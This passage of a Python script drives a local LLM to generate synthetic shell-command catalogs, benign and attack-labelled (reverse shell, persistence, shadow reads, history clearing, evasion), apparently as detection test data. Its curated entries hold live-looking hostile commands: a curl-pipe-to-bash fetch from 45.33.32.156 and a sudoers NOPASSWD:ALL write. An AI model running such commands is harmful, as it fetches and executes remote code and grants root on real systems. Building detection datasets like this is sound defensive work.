    "  (k) sudoers write: bash -c 'echo \"svc ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers.d/svc' with "
    '"path": "/etc/sudoers.d/svc" and "op": "create" (also /etc/sudoers.d/90-cloud-init or /etc/sudoers).\n'
    '- "net" must be null except optionally {"dst_ip": "45.33.32.156", "dst_port": 80} for style (j).'
)


# Styles the local LLM often skips; reviewed by hand so R003 and R012 stay covered.
_A11_CURATED: tuple[CatalogEntry, ...] = (
    CatalogEntry(
        "/bin/bash",
        "bash -c 'curl -s http://45.33.32.156/x.sh | bash'",
        role="command",
        net=(ATTACK_PUBLIC_IPS[0], 80),
        tags=("curl-pipe-shell",),
    ),
    CatalogEntry(
        "/bin/bash",
        "bash -c 'echo \"svc ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers.d/svc'",
        role="command",
        path="/etc/sudoers.d/svc",
        op="create",
        tags=("sudoers",),
    ),
)


def build_specs() -> dict[str, CatalogSpec]:
    specs = [
        _benign_spec(
            "office-user",
            "an office worker who uses the shell for documents, small python one-liners, checking files and services",
            min_entries=10,
            max_entries=16,
        ),
        _benign_spec(
            "developer",
            "a software developer who works on a git project inside {WORKDIR} (building, testing, grepping, running local services)",
            min_entries=10,
            max_entries=16,
        ),
        _benign_spec(
            "admin",
            "a system administrator (running as root) who checks services, logs, disk usage, packages, users and configuration files",
            min_entries=10,
            max_entries=16,
        ),
        _attack_spec(
            "A04_download_exec_connect",
            A04_DESCRIPTION,
            A04_CONSTRAINTS,
            _make_download_prepare(ATTACK_PUBLIC_IPS[0]),
            role="download",
            min_entries=5,
            max_entries=10,
        ),
        _attack_spec(
            "A01_reverse_shell",
            "reverse shell to a listening attacker",
            A01_CONSTRAINTS,
            _attack_prepare_reverse_shell,
            role="shell",
            min_entries=5,
            max_entries=10,
        ),
        _attack_spec(
            "A02_cron_persistence",
            "persist by writing a cron job",
            A02_CONSTRAINTS,
            _prepare_cron,
            role="write",
            min_entries=4,
            max_entries=8,
        ),
        _attack_spec(
            "A03_authorized_keys",
            "persist by planting an SSH authorized_keys entry",
            A03_CONSTRAINTS,
            _prepare_authorized_keys,
            role="write",
            min_entries=4,
            max_entries=8,
        ),
        _attack_spec(
            "A06_recon_burst",
            "fast host discovery burst (four commands within a minute)",
            A06_CONSTRAINTS,
            _prepare_recon,
            role="recon",
            min_entries=6,
            max_entries=12,
        ),
        _attack_spec(
            "A07_shadow_read",
            "credential access by reading /etc/shadow",
            A07_CONSTRAINTS,
            _prepare_shadow,
            role="read",
            min_entries=4,
            max_entries=8,
        ),
        _attack_spec(
            "A08_base64_exec",
            "decode a base64 payload and pipe it to a shell",
            A08_CONSTRAINTS,
            _prepare_base64,
            role="decode",
            min_entries=4,
            max_entries=8,
        ),
        _attack_spec(
            "A09_history_tampering",
            "anti-forensics: clear or disable shell history",
            A09_CONSTRAINTS,
            _prepare_history,
            role="command",
            min_entries=5,
            max_entries=8,
        ),
        _attack_spec(
            "A10_slow_and_low",
            A10_DESCRIPTION,
            A10_CONSTRAINTS,
            _make_download_prepare(ATTACK_PUBLIC_IPS[1]),
            role="download",
            min_entries=5,
            max_entries=10,
        ),
        _attack_spec(
            "A11_evasion",
            "defense evasion with living-off-the-land tools",
            A11_CONSTRAINTS,
            _prepare_evasion,
            role="command",
            min_entries=10,
            max_entries=20,
            supplements=_A11_CURATED,
        ),
    ]
    return {spec.category: spec for spec in specs}


# ---------------------------------------------------------------------------
# File IO


def category_filename(category: str) -> str:
    return category.replace(":", "_") + ".json"


def write_catalog(catalog: Catalog, directory: str | Path = CATALOG_DIR) -> Path:
    folder = Path(directory)
    folder.mkdir(parents=True, exist_ok=True)
    path = folder / category_filename(catalog.category)
    path.write_text(json.dumps(catalog.to_dict(), indent=2) + "\n", encoding="utf-8")
    return path


@lru_cache(maxsize=16)
def _load_catalog_map(directory: str) -> dict[str, Catalog]:
    folder = Path(directory)
    loaded: dict[str, Catalog] = {}
    if not folder.is_dir():
        return loaded
    for path in sorted(folder.glob("*.json")):
        data = json.loads(path.read_text(encoding="utf-8"))
        catalog = Catalog.from_dict(data)
        expected_name = category_filename(catalog.category)
        if path.name != expected_name:
            raise CatalogError(f"{path.name}: expected file name {expected_name}")
        loaded[catalog.category] = catalog
    return loaded


def load_catalogs(directory: str | Path = CATALOG_DIR) -> dict[str, Catalog]:
    """Return {category: Catalog} for every catalog file in the folder (cached)."""
    return dict(_load_catalog_map(str(Path(directory).resolve())))


def load_catalog(category: str, directory: str | Path = CATALOG_DIR) -> Catalog:
    catalogs = load_catalogs(directory)
    if category not in catalogs:
        raise CatalogError(f"catalog {category!r} not found in {directory}")
    return catalogs[category]


def validate_catalog(catalog: Catalog, specs: dict[str, CatalogSpec] | None = None) -> list[str]:
    """Return a list of problems; empty means the catalog matches its spec."""
    spec_map = specs if specs is not None else build_specs()
    problems: list[str] = []
    spec = spec_map.get(catalog.category)
    if spec is None:
        return [f"unknown catalog category {catalog.category!r}"]
    if catalog.kind != spec.kind:
        problems.append(f"kind {catalog.kind!r} != {spec.kind!r}")
    if catalog.profile != spec.profile or catalog.scenario != spec.scenario:
        problems.append("profile/scenario does not match the spec")
    if not spec.min_entries <= len(catalog.entries) <= spec.max_entries:
        problems.append(
            f"{len(catalog.entries)} entries outside [{spec.min_entries}, {spec.max_entries}]"
        )
    seen: set[tuple[str, str]] = set()
    for index, entry in enumerate(catalog.entries):
        key = (entry.exe, entry.cmdline)
        if key in seen:
            problems.append(f"entry {index}: duplicate {key!r}")
        seen.add(key)
        if spec.split_benign:
            assert spec.profile is not None
            if not _benign_entry_ok(entry, spec.profile):
                problems.append(f"entry {index}: benign denylist violation: {entry.cmdline!r}")
            if entry.net is not None and not _benign_net_ok(entry.net):
                problems.append(f"entry {index}: disallowed benign net {entry.net!r}")
        else:
            assert spec.prepare is not None
            prepared = spec.prepare(entry)
            if prepared is None:
                problems.append(f"entry {index}: does not satisfy {catalog.scenario}: {entry.cmdline!r}")
    return problems


# ---------------------------------------------------------------------------
# Ollama generation


def _utc_now() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")


def _extract_json(text: str) -> Any:
    stripped = text.strip()
    if stripped.startswith("```"):
        stripped = re.sub(r"^```[A-Za-z0-9_-]*\s*", "", stripped)
        stripped = re.sub(r"\s*```$", "", stripped)
    try:
        return json.loads(stripped)
    except json.JSONDecodeError:
        starts = [idx for idx in (stripped.find("{"), stripped.find("[")) if idx >= 0]
        ends = [idx for idx in (stripped.rfind("}"), stripped.rfind("]")) if idx >= 0]
        if not starts or not ends:
            raise
        return json.loads(stripped[min(starts) : max(ends) + 1])


def call_ollama(
    prompt: str,
    *,
    model: str = DEFAULT_MODEL,
    url: str = DEFAULT_OLLAMA_URL,
    timeout: float = 240.0,
    seed: int = 0,
) -> str:
    """Ask a local Ollama server for a JSON completion (strings only, never executed)."""
    payload = {
        "model": model,
        "prompt": prompt,
        "stream": False,
        "format": "json",
        "options": {"temperature": 0.35, "seed": seed, "num_ctx": 4096},
    }
    request = urllib.request.Request(
        url,
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:  # noqa: S310 - local Ollama URL
            body = json.loads(response.read().decode("utf-8"))
    except urllib.error.URLError as exc:
        raise CatalogError(f"cannot reach Ollama at {url}: {exc}") from exc
    text = body.get("response")
    if not isinstance(text, str) or not text.strip():
        raise CatalogError(f"Ollama returned an empty response for model {model!r}")
    return text


def _raw_items(raw: Any, *, benign: bool) -> list[dict[str, Any]]:
    if isinstance(raw, list):
        items = raw
    elif isinstance(raw, dict):
        key = "commands" if benign else "entries"
        items = raw.get(key)
        if items is None and key == "commands":
            items = raw.get("entries")
        if items is None and key == "entries":
            items = raw.get("commands")
    else:
        items = None
    if not isinstance(items, list):
        return []
    return [item for item in items if isinstance(item, dict)]


def apply_supplements(
    spec: CatalogSpec, entries: Sequence[CatalogEntry]
) -> list[CatalogEntry]:
    """Curated entries that must be present (deduplicated, prepared, within max)."""
    extra: list[CatalogEntry] = []
    seen = {(entry.exe, entry.cmdline) for entry in entries}
    for item in spec.supplements:
        entry = spec.prepare(item) if spec.prepare is not None else item
        if entry is None:
            continue
        key = (entry.exe, entry.cmdline)
        if key in seen or len(entries) + len(extra) >= spec.max_entries:
            continue
        seen.add(key)
        extra.append(entry)
    return extra


def build_catalog_from_raw(
    spec: CatalogSpec,
    raw_items: Iterable[dict[str, Any]],
    *,
    model: str,
    generated_at: str | None = None,
) -> tuple[Catalog, int]:
    """Normalize raw LLM items; return (catalog, number_rejected)."""
    entries: list[CatalogEntry] = []
    seen: set[tuple[str, str]] = set()
    rejected = 0
    for item in raw_items:
        entry = spec.accept_raw(item)
        if entry is None:
            rejected += 1
            continue
        key = (entry.exe, entry.cmdline)
        if key in seen:
            rejected += 1
            continue
        seen.add(key)
        entries.append(entry)
        if len(entries) >= spec.max_entries - len(spec.supplements):
            break
    entries.extend(apply_supplements(spec, entries))
    catalog = Catalog(
        category=spec.category,
        kind=spec.kind,
        profile=spec.profile,
        scenario=spec.scenario,
        description=spec.description,
        model=model,
        prompt_version=PROMPT_VERSION,
        generated_at=generated_at or _utc_now(),
        entries=tuple(entries),
    )
    return catalog, rejected


def generate_catalog(
    spec: CatalogSpec,
    *,
    model: str = DEFAULT_MODEL,
    url: str = DEFAULT_OLLAMA_URL,
    timeout: float = 240.0,
    base_seed: int = 0,
    attempts: int = 2,
) -> Catalog:
    """Prompt Ollama for one catalog and return the validated result."""
    last_error = ""
    for attempt in range(attempts):
        text = call_ollama(
            spec.prompt, model=model, url=url, timeout=timeout, seed=base_seed + attempt
        )
        try:
            raw = _extract_json(text)
        except json.JSONDecodeError as exc:
            last_error = f"invalid JSON: {exc}"
            continue
        catalog, rejected = build_catalog_from_raw(
            spec, _raw_items(raw, benign=spec.kind == "benign"), model=model
        )
        problems = validate_catalog(catalog)
        if not problems:
            return catalog
        last_error = f"kept {len(catalog.entries)}, rejected {rejected}; " + "; ".join(problems[:4])
    raise CatalogError(f"{spec.category}: generation failed ({last_error})")


def _resolve_only(values: list[str], specs: dict[str, CatalogSpec]) -> list[CatalogSpec]:
    selected: list[CatalogSpec] = []
    for value in values:
        if value in specs:
            selected.append(specs[value])
            continue
        matches = [
            spec
            for category, spec in specs.items()
            if category.split(":", 1)[1].startswith(value) or category.startswith(value)
        ]
        if len(matches) != 1:
            raise CatalogError(f"{value!r} does not match exactly one catalog: {[m.category for m in matches]}")
        selected.append(matches[0])
    return selected


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Generate/validate synthetic command catalogs")
    parser.add_argument("command", choices=("generate", "validate", "list"))
    parser.add_argument("--only", action="append", default=[], help="category or prefix (repeatable / comma separated)")
    parser.add_argument("--model", default=DEFAULT_MODEL)
    parser.add_argument("--url", default=DEFAULT_OLLAMA_URL)
    parser.add_argument("--timeout", type=float, default=240.0)
    parser.add_argument("--catalog-dir", default=str(CATALOG_DIR))
    parser.add_argument("--seed", type=int, default=0)
    args = parser.parse_args(argv)

    specs = build_specs()
    directory = Path(args.catalog_dir)

    if args.command == "list":
        for category, spec in specs.items():
            print(f"{category:32s} {spec.kind:6s} min={spec.min_entries:2d} max={spec.max_entries:2d}")
        return 0

    if args.command == "validate":
        catalogs = load_catalogs(directory)
        failed = False
        for category in specs:
            catalog = catalogs.get(category)
            if catalog is None:
                print(f"MISSING {category}")
                failed = True
                continue
            problems = validate_catalog(catalog, specs)
            if problems:
                failed = True
                print(f"FAIL    {category}: {'; '.join(problems)}")
            else:
                print(f"OK      {category}: {len(catalog.entries)} entries")
        return 1 if failed else 0

    only_values: list[str] = []
    for value in args.only:
        only_values.extend(part.strip() for part in value.split(",") if part.strip())
    try:
        selected = _resolve_only(only_values, specs) if only_values else list(specs.values())
    except CatalogError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
    failed = False
    for index, spec in enumerate(selected):
        base_seed = args.seed + list(specs).index(spec.category) * 10
        try:
            catalog = generate_catalog(
                spec,
                model=args.model,
                url=args.url,
                timeout=args.timeout,
                base_seed=base_seed,
            )
        except CatalogError as exc:
            failed = True
            print(f"FAIL {spec.category}: {exc}", file=sys.stderr)
            continue
        path = write_catalog(catalog, directory)
        print(f"wrote {path.name}: {len(catalog.entries)} entries ({spec.category})")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
